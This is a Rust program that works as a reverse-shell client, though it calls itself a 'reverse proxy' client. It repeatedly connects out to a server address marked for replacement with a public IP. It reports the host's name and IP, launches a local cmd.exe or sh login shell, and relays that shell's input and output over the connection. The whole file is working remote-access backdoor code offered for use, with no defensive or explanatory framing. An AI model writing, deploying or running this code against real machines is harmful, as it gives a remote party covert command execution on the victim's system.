use anyhow::Result;
use serde::Serialize;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::process::{ChildStdin, ChildStdout, Command};

#[tokio::main]
async fn main() -> Result<()> {
    let server_addr = "localhost:5000"; // Replace with your server's public IP

    loop {
        println!("Connecting to reverse proxy server at {}", server_addr);
        match TcpStream::connect(server_addr).await {
            Ok(mut server_stream) => {
                if let Err(e) = send_client_registration(&mut server_stream).await {
                    eprintln!("Failed to send registration: {}", e);
                    tokio::time::sleep(tokio::time::Duration::from_secs(5)).await;
                    continue;
                }

                println!("Connected to reverse proxy server. Waiting for user connection.");
                if let Err(e) = handle_server_connection(server_stream).await {
                    eprintln!("Connection dropped: {}", e);
                }
            }
            Err(e) => {
                eprintln!("Failed to connect to server: {}. Retrying in 5 seconds.", e);
                tokio::time::sleep(tokio::time::Duration::from_secs(5)).await;
            }
        }
    }
}

async fn handle_server_connection(server_stream: TcpStream) -> Result<()> {
    println!("Client connected to server, launching local shell.");

    let mut shell = spawn_local_shell().await?;
    let shell_stdin = shell.stdin.take().expect("Failed to open shell stdin");
    let shell_stdout = shell.stdout.take().expect("Failed to open shell stdout");

    proxy(server_stream, shell_stdin, shell_stdout).await;
    Ok(())
}

async fn spawn_local_shell() -> Result<tokio::process::Child> {
    #[cfg(target_os = "windows")]
    let mut command = Command::new("cmd.exe");
    #[cfg(target_os = "windows")]
    {
        command.args(["/Q"]);
    }

    #[cfg(not(target_os = "windows"))]
    let mut command = Command::new("sh");
    #[cfg(not(target_os = "windows"))]
    {
        command.arg("-l");
    }

    let child = command
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()?;

    Ok(child)
}

async fn send_client_registration(stream: &mut TcpStream) -> Result<()> {
    #[derive(Serialize)]
    struct ClientRegistration {
        hostname: String,
        host_ip: String,
    }

    let hostname = std::env::var("COMPUTERNAME")
        .or_else(|_| std::env::var("HOSTNAME"))
        .unwrap_or_else(|_| "unknown-host".to_string());

    let host_ip = stream
        .local_addr()
        .map(|addr| addr.ip().to_string())
        .unwrap_or_else(|_| "unknown".to_string());

    let registration = ClientRegistration { hostname, host_ip };
    let mut payload = serde_json::to_string(&registration)?;
    payload.push('\n');
    stream.write_all(payload.as_bytes()).await?;

    Ok(())
}

async fn proxy(mut server: TcpStream, mut shell_stdin: ChildStdin, mut shell_stdout: ChildStdout) {
    let server_addr = server.peer_addr().unwrap_or_else(|_| "0.0.0.0:0".parse().unwrap());
    println!("Proxying between server {} and local shell", server_addr);

    let (mut server_reader, mut server_writer) = server.split();

    let shell_to_server = async {
        let mut buffer = [0; 4096];
        loop {
            match shell_stdout.read(&mut buffer).await {
                Ok(0) => break,
                Ok(n) => {
                    if server_writer.write_all(&buffer[..n]).await.is_err() {
                        break;
                    }
                }
                Err(_) => break,
            }
        }
    };

    let server_to_shell = async {
        let mut buffer = [0; 4096];
        loop {
            match server_reader.read(&mut buffer).await {
                Ok(0) => break,
                Ok(n) => {
                    if shell_stdin.write_all(&buffer[..n]).await.is_err() {
                        break;
                    }
                }
                Err(_) => break,
            }
        }
    };

    tokio::select! {
        _ = shell_to_server => {},
        _ = server_to_shell => {},
    }

    println!("Local shell session finished for server {}.", server_addr);
}
